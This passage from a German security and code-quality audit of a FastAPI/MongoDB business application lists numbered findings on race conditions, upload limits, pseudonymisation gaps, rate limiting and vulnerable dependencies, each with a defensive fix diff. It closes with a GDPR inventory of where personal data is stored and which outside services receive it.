Doppelklick — buchen dasselbe Muster zweimal ein. Läuft parallel ein Split
(`$inc`), überschreibt das absolute `$set` dessen Ergebnis: aus 10.000 minus
4.000 Split minus 100 Muster werden 9.900 statt 5.900, und 13.900 Stück sind im
Umlauf. Bei zwei Erstbuchungen entstehen zwei Musterartikel zum selben Artikel.

**Fix:** Erst atomar reservieren, dann buchen; im Musterlager `$inc` statt `$set`.

```diff
+    res = await db.packing_items.find_one_and_update(
+        {"id": item["id"], "sample_request": {"$ne": None},
+         "quantity_production": {"$gte": quantity}},
+        {"$inc": {"quantity_production": -quantity, "quantity_packed": -quantity},
+         "$set": {"sample_request": None, "updated_at": now}})
+    if res is None:
+        raise HTTPException(status_code=409, detail="Auftrag bereits erledigt oder Menge reicht nicht")
```

```diff
-    update = {"$set": {"quantity": new_quantity, "updated_at": now}}
+    update = {"$inc": {"quantity": quantity}, "$set": {"updated_at": now}}
```

plus `create_index([("article_id", 1), ("property_hash", 1)], unique=True)` in
`server.py`.

**Aufwand:** M

---

### #87 | mittel | K — Gleichzeitigkeit erzeugt zweite Auftragsbestätigung und zweite Logistikposition | `backend/routes/sales.py:1695-1757`, `backend/routes/purchase.py:758-829`, `backend/routes/warehouse.py:475-585`

**Problem:** Der Doppelschutz aus §5.5e und Fix #14 prüft mit `find_one` und
schreibt danach. Zwischen Prüfung und Schreiben liegt ein `await`, und es gibt
keinen Unique-Index, der den zweiten Schreiber abfangen würde — in `server.py`
werden nur Indizes für `stock_articles`, `number_counters` und `sent_emails`
angelegt. Bei `send_to_logistics` liegt zwischen der Prüfung von
`sent_to_logistics` und dem Setzen des Kennzeichens sogar der komplette Insert.

**Risiko:** Zwei Nutzer klicken gleichzeitig „Bestellt" oder „an Logistik geben":
zwei Auftragsbestätigungen mit eigener Nummer zum selben Angebot, oder zwei
Verpackungspositionen über dieselbe Ist-Menge. Beides ist genau das, was #12 und
#14 verhindern sollten — sie decken nur den Fall nacheinander ab.

**Fix:** Bedingt reservieren statt prüfen, und einen Unique-Index als Netz.

```diff
+await db.order_confirmations.create_index(
+    "purchase_order_id", unique=True,
+    partialFilterExpression={"purchase_order_id": {"$type": "string"}})
```

```diff
-    if item.get("sent_to_logistics"): continue
+    res = await db.purchase_orders.update_one(
+        {"id": order_id, f"items.{idx}.sent_to_logistics": {"$ne": True}},
+        {"$set": {f"items.{idx}.sent_to_logistics": True}})
+    if res.modified_count == 0:
+        results.append({"position": idx, "error": "bereits an die Logistik gegeben"}); continue
+    try:
+        await db.packing_items.insert_one(packing_item)
+    except Exception:
+        await db.purchase_orders.update_one(
+            {"id": order_id}, {"$unset": {f"items.{idx}.sent_to_logistics": ""}})
+        raise
```

**Aufwand:** S bis M · Einstufung **zu prüfen**: das Zeitfenster ist im Code
sichtbar, ein Eintritt wurde nicht nachgestellt.

---

### #88 | mittel | K — `created_at` mal Text, mal Datum: Übersichten sortieren falsch | `backend/routes/purchase.py:1014, 1035, 1061, 2285` gegen `backend/routes/sales.py:713, 877, 1754, 1818`

**Problem:** Dieselbe Krankheit, die §5.5a für die Lagerpositionen beschreibt,
steckt noch in den Belegen: einige Erzeuger schreiben ein `datetime`, andere
`isoformat()`. MongoDB sortiert erst nach Typ, dann nach Wert, und Datum steht
vor Text.

**Risiko:** `uebersicht()` sortiert absteigend nach `created_at`. Alle Belege mit
echtem Datum — Schnellanlagen und Bestellungen aus der Einkaufsanfrage — stehen
dauerhaft oben, unabhängig vom Alter. Mit Seitengrenzen verschiebt sich zusätzlich
die Aufteilung, sodass Belege beim Blättern doppelt oder gar nicht erscheinen.

**Fix:** Überall `datetime` schreiben, wie es die Lagerseite seit 2026-08-19 tut,
und für den Bestand ein idempotentes Skript analog
`migrate_packing_item_dates` für `sales_quotes`, `purchase_orders`,
`order_confirmations` und `invoices`.

**Aufwand:** M

---

### #89 | mittel | K — „Gutschrift verrechnen" lässt die Rechnung unberührt | `backend/routes/invoices.py:464-503`

**Problem:** `settle_credit_note` mit `settlement_type=verrechnung` setzt
`settled_invoice_id` an der Gutschrift, schreibt aber weder eine Zahlung noch
`paid_amount` an die Rechnung — anders als `confirm_payment` mit
`credit_note_ids`, das genau dafür den Weg hat. Zusätzlich fehlt
`settlement_status: "offen"` im Filter des Updates, und die Zuordnung prüft
nicht, ob Gutschrift und Rechnung denselben Kunden haben.

**Risiko:** Die Rechnung bleibt offen und wird gemahnt, obwohl die Gutschrift als
verrechnet gilt. Und ein Guthaben von Kunde B kann eine Rechnung von Kunde A
tilgen; danach stimmen Kundenguthaben und DATEV-Debitor nicht mehr.

**Fix:** Die Verrechnung über denselben Pfad wie `confirm_payment` führen
(`$push payments` mit dem Gutschriftbetrag) und beide Stellen um den
Kundenvergleich ergänzen:

```diff
-    await db.credit_notes.update_one({"id": cn_id}, {"$set": {...}})
+    res = await db.credit_notes.update_one(
+        {"id": cn_id, "settlement_status": "offen",
+         "customer_id": invoice.get("customer_id")},
+        {"$set": {...}})
+    if res.modified_count == 0:
+        raise HTTPException(status_code=409,
+                            detail="Gutschrift gehoert zu einem anderen Kunden oder ist bereits verrechnet")
```

**Aufwand:** M

---

### #90 | mittel | D — Die Pseudonymisierung eines Mitarbeiters erfasst Altbelege nicht | `backend/routes/helpers/loeschen.py:277-291`, `backend/routes/helpers/auskunft.py:188-192, 217, 222, 254`

**Problem:** Die Auskunft weiß, dass Altbelege die E-Mail-Adresse statt der ID
tragen, und sucht ausdrücklich nach `audit_log.user_email`, `created_by_email`
und Adressen in `created_by`. Das Löschen tut das nicht: `loesche_mitarbeiter`
pseudonymisiert allein den Satz in `users`.

**Risiko:** Solange `migrate_nutzer_ids` nicht gelaufen ist, steht die Adresse
eines ausgeschiedenen Mitarbeiters weiterhin in Belegen, Verläufen und
Musterbewegungen. Auskunft und Löschung laufen damit genau so auseinander, wie es
das Modul-Dokument verhindern will.

**Fix:** Entweder beim Löschen mitziehen oder die Migration erzwingen.

```diff
+    adresse = (user.get("email") or "").lower()
+    for f in auskunft.MITARBEITER:
+        if f.sammlung == "users":
+            continue
+        for feld in f.felder:
+            await db[f.sammlung].update_many({feld: adresse}, {"$set": {feld: user["id"]}})
     await db.users.update_one({"id": user["id"]}, {"$set": mitarbeiter_pseudonym(user)})
```

Alternativ im Endpunkt mit 409 abbrechen, solange noch Adressen gefunden werden,
und auf die Migration verweisen.

**Aufwand:** M

---

### #91 | mittel | S — Uploads landen vollständig im Speicher, bevor die Größe geprüft wird | `backend/routes/invoices.py:2613-2618`, `backend/routes/logistics.py:816-818, 863-865`

**Problem:** `content = await file.read()` liest die ganze Datei, erst danach
prüft `pruefe_upload` die Größe gegen 25 MB. Im Server-Stack deckelt Caddy bei
100 MB, im Dev-Stack gibt es gar keine Grenze. Geprüft wird außerdem nur die
Endung: anders als bei den E-Mail-Anlagen, wo `%PDF` verlangt wird, fehlt jede
Inhaltsprüfung.

**Risiko:** Der einzige Arbeitsprozess hält pro gleichzeitigem Upload bis zu
100 MB im Speicher — ein angemeldeter Nutzer legt den Dienst damit lahm. Und eine
beliebige Datei mit der Endung `.pdf` wird als PDF gespeichert und später als PDF
geöffnet. Die Starlette-Version dieses Projekts hat zusätzlich mehrere bekannte
Lücken im Multipart-Parser (siehe #96).

**Fix:** In Blöcken lesen und dabei abbrechen, plus Signaturprüfung je Endung.

```diff
+async def lese_begrenzt(file: UploadFile) -> bytes:
+    teile, gesamt = [], 0
+    while chunk := await file.read(1024 * 1024):
+        gesamt += len(chunk)
+        if gesamt > MAX_UPLOAD_BYTES:
+            raise HTTPException(status_code=413, detail="Datei zu gross")
+        teile.append(chunk)
+    return b"".join(teile)
```

**Aufwand:** S

---

### #92 | mittel | S — Keine Längengrenzen, und 100 MB gelten für jeden Pfad | `backend/models/` (kein `max_length`), `deploy/Caddyfile:13-15`

**Problem:** Kein einziges Feld hat eine Längenbegrenzung, und das
Körpergrößen-Limit von Caddy gilt für alle Pfade, also auch für den Anmelde-
Endpunkt. Oberhalb von 16 MB lehnt MongoDB ab, darunter wird alles gespeichert:
eine 12 MB große Notiz, eine 12 MB große Preiskalkulation, beliebig tiefe
Template-Werte.

**Risiko:** Weniger Datenverlust als Verfügbarkeit. Die Übersichten lesen ohne
Feldauswahl, ziehen die Blobs also mit; das PDF rendert die Notiz mit WeasyPrint
im einzigen Arbeitsprozess. Ein einzelner Beleg blockiert damit alle Nutzer für
Minuten. Unangemeldete Anfragen mit 100 MB Rumpf an den Login sind zusätzlich
Ressourcenverschwendung ohne Gegenwert.

**Fix:**

```diff
-	request_body {
-		max_size 100MB
-	}
+	@uploads path /api/incoming-invoices /api/registered-freight/*/upload-document /api/registered-freight/*/upload-delivery-note
+	request_body @uploads { max_size 100MB }
+	request_body { max_size 4MB }
```

und an den Freitextfeldern `Field(None, max_length=20000)`. Vorher prüfen, ob
Positionsanhänge als Base64 über JSON laufen; dann gehört deren Pfad ebenfalls in
den Upload-Matcher.

**Aufwand:** S für Caddy, M für die Modelle

---

### #93 | mittel | S+D — Ausgeschiedene Mitarbeiter zählen weiter als interne Empfänger | `backend/routes/helpers/versand.py:148-156`

**Problem:** Die Liste der internen Adressen liest **alle** Nutzer, ohne Filter
auf `is_active` oder `geloescht_am`.

**Risiko:** Ein entlassener Mitarbeiter bleibt gültiger Empfänger für jeden
Beleg. Trägt seine hinterlegte Adresse eine eigene Domain, öffnet sie über die
Domainregel zusätzlich alle Adressen dieser Domain für alle Kollegen. Im
Protokoll erscheinen solche Versände als `intern` und damit unauffällig.

**Fix:**

```diff
-    for nutzer in await db.users.find({}, {"_id": 0, "email": 1}).to_list(None):
+    for nutzer in await db.users.find(
+            {"is_active": {"$ne": False}, "geloescht_am": None},
+            {"_id": 0, "email": 1}).to_list(None):
```

**Aufwand:** S

---

### #94 | mittel | S — Der Versand kennt weder Bremse noch Wiederholungsschutz | alle sechs Versender, z. B. `backend/routes/sales.py:2032`, `backend/routes/invoices.py:2392`

**Problem:** Es gibt keine Ratenbegrenzung auf den Versand-Endpunkten, keine
Prüfung auf einen bereits erfolgten Versand und keine Zusammenfassung über
Beleg, Empfänger und Zeitfenster. Jeder Aufruf rendert zusätzlich ein PDF, bei
Rechnungen samt ZUGFeRD-XML, **bevor** überhaupt geprüft wird, ob ein Schlüssel
konfiguriert ist.

**Risiko:** Ein Mitarbeiter kann dieselbe Rechnung hundertfach an den Kunden
schicken. Das Kontingent bei Resend ist erschöpfbar, wodurch echte Versände mit
502 scheitern, und das PDF-Rendering ohne Mailkosten ist ein billiger Weg, den
einzigen Arbeitsprozess zu beschäftigen.

**Fix:** Den vorhandenen `SlidingWindowLimiter` wiederverwenden, etwa 20 Mails je
Nutzer und 10 Minuten, und vor dem Rendern auf den Schlüssel prüfen. Optional
eine Rückfrage, wenn zu demselben Beleg und Empfänger in der letzten Minute
bereits ein Protokolleintrag steht.

**Aufwand:** S bis M

---

### #95 | mittel | D — „Kunde inaktiv" hat keinerlei Wirkung | `backend/models/customer.py:66`, `backend/routes/customers.py:197-206`

**Problem:** Das Feld `is_active` lässt sich am Kunden setzen, wird aber nirgends
gelesen: weder in `sales.py` noch in `purchase.py` noch in `invoices.py` noch in
der Empfängerprüfung. Die Liste filtert allein auf `geloescht_am`.

**Risiko:** Für Art. 18 und Art. 21 DSGVO — Einschränkung der Verarbeitung und
Widerspruch — gibt es damit keinen technischen Weg außer der unumkehrbaren
Pseudonymisierung. Ein Kunde, der gesperrt werden soll, steht weiter in jeder
Auswahlliste, und Belege sowie Mails gehen weiter an ihn.

**Fix:** Die Kundenliste standardmäßig auf `{"is_active": {"$ne": False}}`
filtern, gesperrte Kunden in der Empfängerprüfung ablehnen und in der Oberfläche
kennzeichnen.

**Aufwand:** M

---

### #96 | mittel | S — Abhängigkeiten mit bekannten Lücken, geprüft gegen OSV | `backend/requirements.txt`

**Problem:** 21 der 96 festgeschriebenen Pakete haben Treffer. Nach Relevanz für
diese Anwendung:

| Paket | Version | Kern | Erreichbar? |
|---|---|---|---|
| `starlette` | 0.37.2 | CVE-2024-47874 Multipart-DoS, dazu sechs weitere bis 1.3.1 | **ja** — drei Upload-Endpunkte, unauthentifizierter Teil über den Parser |
| `python-multipart` | 0.0.20 | sieben Lücken bis 0.0.31, unter anderem unbegrenzte Teil-Header und Parameter-Schmuggel | **ja**, derselbe Pfad |
| `weasyprint` | 66.0 | CVE-2025-68616 und CVE-2026-55073 sind SSRF | **nein** — der Ressourcen-Filter aus #5 lässt nur `data:` durch |
| `lxml` | 6.0.1 | CVE-2026-41066 XXE in `iterparse` | **nein** — es wird ausschließlich selbst erzeugtes XML geparst |
| `cryptography` | 45.0.7 | sieben Treffer, überwiegend Zertifikatspfade und PKCS#7 | mittelbar über TLS-Bibliotheken |
| `PyJWT` | 2.10.1 | sechs Treffer, alle im Umfeld von `PyJWKClient` und `crit` | **nein** — feste HS256-Liste, kein JWKS |
| `pillow` | 11.3.0 | 18 Treffer, Speicherfehler beim Bildlesen | mittelbar über WeasyPrint beim Rendern des hinterlegten Logos |
| `urllib3`, `requests` | 2.5.0 / 2.32.5 | Dekompressionsbomben, Header über Origins hinweg | nur gegen einen bösartigen Resend-Endpunkt |
| `ecdsa`, `python-jose`, `zeep`, `boto3`, `pandas`, `numpy` | — | diverse | **gar nicht** — keines wird importiert (siehe #104) |

Das Frontend ist zur Laufzeit sauber: `axios 1.19.0`, `dompurify 3.4.13`,
`react-router 7.18.2` haben keine offenen Treffer. Die 36 Meldungen von
`npm audit` betreffen ausschließlich die Build-Kette von `react-scripts` und
landen nicht im Browser.

**Fix:** Zuerst die beiden erreichbaren heben, das ist ein Versionssprung ohne
Codeänderung an der Anwendung:

```diff
-fastapi==0.110.1
-starlette==0.37.2
-python-multipart==0.0.20
+fastapi==0.115.6
+starlette==0.41.3
+python-multipart==0.0.31
```

Danach einmal `python -m pytest tests/` gegen den laufenden Dienst. Die übrigen
im nächsten Wartungsfenster, zusammen mit dem Ausmisten aus #104.

**Aufwand:** M

---

## Kleinbefunde

Alle mit Fundstelle, keiner mit eigener Wirkung, die über Härtung oder Hygiene
hinausgeht. Aufwand durchgehend S, sofern nicht anders vermerkt.

| # | Kat. | Fundstelle | Befund und Fix |
|---|---|---|---|
| #97 | S | `backend/routes/auth.py:169-177`, `helpers/auth.py:109` | Das Download-Token ist an den Pfad gebunden, aber nicht an die Methode, und `/api/auth/download-token` ist als Pfad zugelassen — daraus ließe sich eine endlos verlängerte Kette bauen. Für jemanden, der schon ein Anmelde-Token hat, ist der Gewinn null. `method: "GET"` mit ins Token, `/api/auth/` ausschließen. |
| #98 | S | `backend/routes/helpers/rate_limit.py:174-180` | `client_ip` liest `X-Forwarded-For` **vor** `request.client`, obwohl uvicorn den Wert hinter Caddy bereits korrekt setzt. Wer das Backend direkt erreicht, verschafft sich je Anfrage einen neuen Zähler. Header-Zweig hinter eine Umgebungsvariable legen. |
| #99 | S | `backend/routes/auth.py:134`, `:204` | bcrypt läuft synchron im Ereignisschleifen-Thread; jeder Anmeldeversuch blockiert den einzigen Arbeitsprozess für rund 250 ms. `await run_in_threadpool(verify_password, …)`. |
| #100 | S | `backend/routes/helpers/permissions.py:69-75` | Die Ableitung „POST auf eine Sammlung ist Anlegen" stuft `bulk-delete` als `can_create_*` ein. Heute unschädlich, weil alle drei Sammellöschungen zusätzlich auf Administrator prüfen — die nächste ohne diese Prüfung liefe aber unter dem falschen Recht. Endet der letzte Pfadabschnitt auf `delete`, die Handlung als Löschen einstufen. |
| #101 | K | `backend/routes/auth.py:386` | `update_user` prüft die E-Mail-Adresse nicht auf Eindeutigkeit, und es gibt keinen Index auf `users.email`. Zwei Konten mit derselben Adresse melden sich uneindeutig an. Prüfung ergänzen, `create_index("email", unique=True)`. |
| #102 | S | `backend/routes/helpers/auth.py:66` | bcrypt kürzt still bei 72 Byte; geprüft wird nur die Mindestlänge. Ein langes Passwort wirkt kürzer, als der Nutzer glaubt. Obergrenze prüfen und melden. |
| #103 | K | `backend/services/pdf_service.py:1558`, `backend/routes/sales.py:1964` | Das PDF wird unter einem vorhersehbaren Namen in `/tmp` geschrieben. Zwei gleichzeitige Abrufe desselben Belegs überschreiben sich, der erste Leser bekommt Bruchstücke, danach schlägt der zweite fehl. Bricht der Client ab, bleibt die Datei liegen. Über Bytes ausliefern wie bei der Rechnung, dann entfällt beides. |
| #104 | S | `backend/requirements.txt` | Über 40 Pakete werden nie importiert: `boto3`, `zeep`, `python-jose`, `pandas`, `numpy`, `schedule`, `typer`, `oauthlib`, `passlib`, `reportlab`, `qrcode`, `xmltodict`, dazu `pytest`, `black`, `flake8`, `mypy` im Laufzeit-Image. Jedes ist Angriffsfläche ohne Gegenwert und muss trotzdem gepflegt werden. Auf Laufzeit und Entwicklung aufteilen. Aufwand M. |
| #105 | S | `backend/server.py:78` | `/docs`, `/redoc` und `/openapi.json` sind aktiv; erreichbar sind sie derzeit nur, weil Caddy ausschließlich `/api/*` weiterleitet. Eine einzige Compose-Zeile trennt das Schema von der Öffentlichkeit. Hinter eine Umgebungsvariable legen. |
| #106 | S | `docker-compose.server.yml:54-155` | Keine Härtungsschalter: `no-new-privileges`, `cap_drop`, `read_only` fehlen; das Backend-Image trägt `build-essential` und `curl` mit sich. Ergänzen, Compiler in eine Build-Stufe verschieben. Aufwand M. |
| #107 | S | `deploy/backup.sh:127`, `deploy/restore.sh:120-165` | Das Datenbankpasswort steht als Argument in der Prozessliste von Host und Container, während die Passphrase vorbildlich über eine Datei übergeben wird. Über eine Konfigurationsdatei per `stdin` reichen. |
| #108 | S | `backend/server.py:121-140`, `frontend/nginx.conf` | Alle Sicherheits-Header setzt allein Caddy. Der Dev-Stack und jeder spätere Betrieb ohne Caddy laufen ohne `nosniff`, ohne Inhaltsregeln, ohne Framing-Schutz. Eine kleine Middleware im Backend und `add_header` in der nginx-Konfiguration als zweite Lage. |
| #109 | S | `backend/models/common.py:142`, `backend/routes/customer_files.py:176` | Der Inhaltstyp einer Kundendatei kommt ungeprüft vom Client und geht als `Content-Type` wieder hinaus. Durch `attachment` und `nosniff` heute abgefangen. Typ serverseitig aus der Endung ableiten. |
| #110 | S | `backend/routes/invoices.py:2769`, `backend/routes/logistics.py:916` | Die Auslieferung nimmt den Pfad aus der Datenbank, ohne ihn gegen das Basisverzeichnis zu prüfen. Derzeit kann ihn kein Endpunkt setzen; sobald ein Import dazukommt, ist es ein Leseweg auf beliebige Dateien. `realpath` prüfen oder nur den Dateinamen speichern. |
| #111 | S | `backend/models/settings.py:106`, `backend/routes/settings.py:54-75` | `logo_data` hat serverseitig weder Größen- noch Formatprüfung; das 2-MB-Limit existiert nur im Browser. Validator ergänzen. |
| #112 | K | `backend/routes/settings.py:193` | Die Größenprüfung für E-Mail-Anlagen erlaubt 25 MB, das Dokumentlimit von MongoDB liegt bei 16 MB — zwischen 12 und 25 MB endet der Upload in einem Fehler statt in einer klaren Absage. Auf 10 MB begrenzen und vor dem Dekodieren prüfen. |
| #113 | D | `backend/services/email_service.py:126`, `backend/routes/logistics.py:114` | Bei jedem gescheiterten Versand steht die Empfängeradresse im Container-Log, dazu die rohe Antwort fremder Webhooks. Die Domain genügt; das Protokoll kennt den Empfänger ohnehin. |
| #114 | D | `frontend/src/components/SupplierDetailPage.js:90` | `console.log` gibt beim Speichern den vollständigen Lieferanten samt Ansprechpartnern aus. Zeile entfernen; die übrigen 81 Aufrufe protokollieren Fehlerobjekte, die den Bearer-Token enthalten können — zentral auf Status, Pfad und Meldung kürzen. |
| #115 | D | `backend/routes/helpers/auskunft.py:137` | Die Kundenauskunft enthält Provisionssatz und -betrag des Handelsvertreters. Das ist die Angabe über eine andere Person und zudem eine Kalkulationsgröße. Wie Einkaufspreis und Lieferant als intern kennzeichnen. |
| #116 | D | `backend/routes/helpers/auskunft.py:45` | `IMMER_OHNE` kennt `user_email` nicht — Altbelege geben damit Mitarbeiteradressen in der Kundenauskunft heraus. Feld ergänzen, `sales_representative` als intern kennzeichnen. |
| #117 | D | `backend/tests/test_auskunft.py:137`, `backend/routes/sales.py:2952` | `production_plan` führt Kundenname und -nummer im Altbestand, gilt aber als ohne Personenbezug; `decorated_articles` speichert den Klarnamen des Mitarbeiters. Beides in die Fundstellentabellen aufnehmen. |
| #118 | D | `backend/routes/auth.py:219-242` | `set-password` prüft `geloescht_am` nicht; ein Administrator kann einem pseudonymisierten Konto ein Passwort setzen. Wirkungslos, weil `is_active` false bleibt, aber inkonsistent zum Riegel. |
| #119 | D | `docker-compose.server.yml:34-61` | Die Anwendung greift als Mongo-Administrator auf die Datenbank zu. Ein Nutzer mit `readWrite` auf die eine Datenbank genügt; das Sicherungsskript darf weiter den Administrator nutzen. Aufwand M wegen Volume-Migration. |
| #120 | D | `backend/server.py:193-200` | `sent_emails` hat keine Frist und keinen ablaufenden Index, enthält aber Klartextadressen. Die Frist ist eine Betreiberentscheidung und steht bereits in Abschnitt C; technisch wäre es ein `expireAfterSeconds`-Index. |
| #121 | D | `frontend/src/components/DatenschutzPage.js:40-46`, `ImpressumPage.js:40-50` | Beide Seiten nennen den Entwickler als Verantwortlichen, sprechen von Cookies, die es nicht gibt, beschreiben eine offene Registrierung und nennen weder Resend noch Make.com als Empfänger. Beim Einsatz beim Kunden ist dieser verantwortlich. Texte aus den Firmendaten speisen, Empfängerliste aus der vorhandenen Tabelle rendern. Aufwand S bis M. |
| #122 | K | `backend/routes/sales.py:2139` | `convert-to-purchase-order` zieht die Bestellnummer, **bevor** Freigabe und Doppelbestellung geprüft werden. Jeder abgelehnte Versuch verbraucht eine Nummer — eine Lücke, die anders als beim Löschen nicht erklärbar ist. Nummer nach den Prüfungen ziehen, wie es die Rechnung seit #42 tut. |
| #123 | K | `backend/routes/helpers/variants.py:112` gegen `frontend/src/utils/itemFingerprint.js:67` | Die Spiegelung ist nicht mehr deckungsgleich: das Frontend kennt `compound_materials` nicht, und Zahlen werden unterschiedlich normalisiert (Backend rundet auf zwei Stellen, das Frontend wandelt in Text). Zwei Positionen mit verschiedenem Verbund gelten im Browser als Dublette, im Server nicht. |
| #124 | K | `backend/services/template_renderer.py:117` gegen `frontend/src/components/shared/templateValueFormat.js:31` | Die Bedingungsauswertung vergleicht im Frontend als Text, im Backend gegen die rohen Werte. Bei numerischen Auslösern zeigt die Maske ein Feld, das im PDF fehlt. `str()` auf beiden Seiten. |
| #125 | K | `backend/server.py:229-233` | Der Hintergrundprozess wird beim Herunterfahren nicht abgebrochen. `app.state.scheduler_task.cancel()` ergänzen. |
| #126 | K | `backend/routes/helpers/numbering.py:65`, `backend/services/logistics_service.py:677` | Das Jahr für die Belegnummer kommt aus der Containerzeit, die auf UTC steht. In der ersten Stunde des neuen Jahres bekommt ein Beleg deutscher Zeit noch die Vorjahresnummer. Zeitzone an einer Stelle festlegen. |
| #127 | K | `backend/routes/customers.py:365` | `add_delivery_address` nimmt ein freies Objekt; ein `null` in der Straße macht den Kundensatz für die Detailseite unlesbar. Auf das vorhandene Adressmodell umstellen. |
| #128 | K | `backend/services/logistics_service.py:1035` | Scheitert nach der FIFO-Entnahme das Anlegen der Zielposition, ist die Menge aus den Losen heraus und nirgends angekommen. Entnahme bei Fehler zurückbuchen. |
| #129 | K | `backend/services/logistics_service.py:557-580` | Die Übergabe geplanter Auslagerungen liest und schreibt ohne Bedingung; eine zwischenzeitlich aufgehobene Planung wird trotzdem übergeben. Ein Fehler an einer Position bricht zudem den ganzen Durchlauf ab. Bedingung in den Filter, Fehler je Position fangen. |
| #130 | K | `backend/routes/invoices.py:684, 798, 1096` | Mahnung, Überfälligenliste und Provisionsliste lesen `company_name`; Kunden haben `company`. Firmenkunden erscheinen dort namenlos. |
| #131 | K | `backend/routes/dashboard.py:13` | Das Dashboard hängt bewusst nur an „angemeldet". Ein Mitarbeiter ohne jedes Leserecht sieht dort Anzahl der Kunden und Rechnungen, überfällige Rechnungen und die Provisionssumme des Monats — empirisch bestätigt. Namen oder Belege sind nicht dabei. Entweder Kennzahlen je Modulrecht ausblenden oder die Ausnahme bewusst dokumentieren. |
| #132 | K | `backend/models/settings.py:193-196` | `revenue_this_month`, `outstanding_payments`, `recent_invoices` und `top_customers` stehen im Modell, werden nie befüllt und nirgends gelesen. Entfernen. |
| #133 | S | `test_reports/iteration_12.json:35, 95` | Eine vollständige Make.com-Adresse steht weiterhin im aktuellen Stand und in fünf Commits auf `origin/main`, obwohl #2 die Schwärzung als erledigt führt. Die Webhooks sind seit dem 2026-09-10 neu erzeugt, die Adresse ist also tot. `test_reports/` aus der Versionierung nehmen. |
| #134 | S | `DEPLOYMENT-CHECKLIST.md`, `README-Docker.md:226` | Die Checkliste stammt aus der Emergent-Zeit und beschreibt die offene Registrierung als Weg zum ersten Administrator. `README-Docker.md` empfiehlt als Fehlersuche, allen Nutzern per `updateMany` Administratorrechte zu geben — ein Einzeiler, der das gesamte Rechtekonzept aushebelt. Beides streichen. |
| #135 | K | `deploy/restore.sh:116-141` | Nach jeder Übung bleibt eine vollständige Kopie der Datenbank als `business_central_probe` liegen, bis jemand sie von Hand entfernt. Am Ende automatisch verwerfen. |
| #136 | S | `docker-compose.server.yml:157-162` | Datenbank- und Upload-Volumes liegen unverschlüsselt auf der Platte des Hosters, während die Sicherungen verschlüsselt sind. Verschlüsselung des Wirtssystems, Betreiberentscheidung. |
| #137 | K | `backend/routes/helpers/templates.py:49`, `backend/services/email_service.py:322-467` | Stille `except`-Blöcke: ein Datenbankfehler beim Laden der Template-Schnappschüsse lässt PDFs ohne Feldbeschriftungen entstehen, ohne dass es irgendwo auffällt. Mindestens protokollieren. |
| #138 | K | `frontend/src/components/ProductionPlanPage.js:62`, `WarenEingangTab.js:195`, `useSamples.js:38` | Leere `catch`-Zweige beim Laden von Auswahllisten: das Feld bleibt leer, ohne Hinweis. Fehler melden. |

---
## C) Datenschutz — Bestandsaufnahme

Keine Rechtsberatung. Beschrieben ist, was der Code tut.

### Welche personenbezogenen Daten liegen wo

| Datenfeld | Sammlung / Ort | Wofür | Löschung, wie sie der Code umsetzt |
|---|---|---|---|
| Adresse, Vor- und Nachname, Rolle, Rechte, Passworthash | `users` | Zugang, Zuordnung „wer war das" | **nie gelöscht, immer pseudonymisiert**: Adresse wird zum Platzhalter, Name zu „Geloeschter Nutzer", Hash zufällig, Konto gesperrt. Keine Frist |
| Nutzer-ID an Belegen (`created_by`, `updated_by`, `approved_by`, `uploaded_by`, `sent_by`) | fast alle Belegsammlungen | Nachvollziehbarkeit | bleibt dauerhaft; Auflösung über `users`. **Altbestand mit Adresse statt ID wird beim Löschen nicht erfasst** (#90) |
| Firma, Name, Rechnungs- und Lieferanschriften, Ansprechpartner, Steuernummer, Notizen | `customers` | Stammdaten, Belegempfänger | ohne Beleg vollständig gelöscht; mit Beleg gesperrt, Kontaktdaten und Notizen entfernt. Firmenname und Rechnungsanschrift bleiben (§ 14 UStG). Keine Frist |
| Name, Anschrift, drei Postfächer, Ansprechpartner, Notizen | `suppliers` | Stammdaten, Rechnungsaussteller | ebenso; Name und Anschrift bleiben |
| Name, Anschrift, Steuernummer, Adresse, Telefon, Provisionssätze | `commission_partners` | Handelsvertreter-Abrechnung | **hart gelöscht, ohne Referenzprüfung** (#85) |
| Kundenname, Ansprechpartner, Notizen, Empfängeradressen | alle Belegsammlungen der Kette | Belege | Ansprechpartner und interne Notizen werden entfernt; `notes` bleibt bewusst, es ist gedruckter Belegtext |
| Kundenname, Ansprechpartner, zwei Postfächer | `running_sheets` | Laufzettel | Ansprechpartner wird entfernt, **die beiden Postfächer nicht** (#83) |
| Empfängeradresse, Betreff, Anhangsnamen, Absender-ID | `sent_emails` | Versandprotokoll | **keine Frist, kein ablaufender Index**; Adresse überlebt die Kundenlöschung (#83, #120) |
| Betreff, Beschreibung, Nutzer-ID, Zeitpunkt | `customer_history` | Kontakthistorie | einzeln löschbar, mit dem Kunden vollständig |
| Dateiname, Inhalt als Base64, Hochladender | `customer_files` | Druckdaten | mit dem Kunden vollständig gelöscht |
| Eingangsrechnungen als Datei, oft mit Bankverbindung | `/app/uploads/incoming_invoices` | Buchhaltung | Datei wird mit dem Datensatz entfernt |
| Frachtpapiere als Datei, teils mit Namen und Unterschrift | `/app/backend/uploads/freight_docs` | Fracht | Einzeldokument ja, **beim Löschen der ganzen Fracht bleiben sie liegen** (#84) |
| Geschäftsführung, Telefon, Adresse, Bankverbindung | `company_settings` | Briefkopf | Daten des Betreibers, nicht Dritter |
| Adresse und Herkunfts-IP bei Fehlversuchen | Arbeitsspeicher der Anmeldebremse | Schutz vor Durchprobieren | nur im Prozess, nach Neustart weg; **keine Persistenz** |
| Empfängeradresse bei gescheitertem Versand | Container-Log | Fehlersuche | Rotation nach Größe, keine Zeitgrenze (#113) |
| Token und schlanker Nutzerdatensatz | `localStorage` im Browser | Sitzung | bei Abmeldung und bei 401 entfernt |

### Wohin Daten das Haus verlassen

| Empfänger | Region | Was geht hinaus | Zweck laut Code |
|---|---|---|---|
| **Resend** | USA, EU-Region nur über das Dashboard wählbar und im Code nicht nachweisbar | Empfängeradresse, Betreff, Mailtext mit Kunden- und Belegdaten, Anhänge: Beleg-PDF mit Rechnungsanschrift, ZUGFeRD-XML, Druckdaten | Belegversand |
| **Make.com, Transport** | nicht im Code belegt | automatisch nur die **zweistellige** Postleitzahl und Gewichte; manuell zusätzlich volle Postleitzahl und Warenwert. Keine Namen, keine Anschriften | Frachtkalkulation |
| **Make.com, Preise** | dito | Produktspezifikationen, keine Personendaten | Preiskalkulation |
| **Let's Encrypt** | USA | Domainname und Server-Adresse | TLS-Zertifikat |
| **Sicherungsziel** | Wahl des Betreibers, derzeit **nicht gesetzt** | vollständige Datenbank und beide Upload-Volumes, mit AES-256 verschlüsselt | Wiederherstellbarkeit |
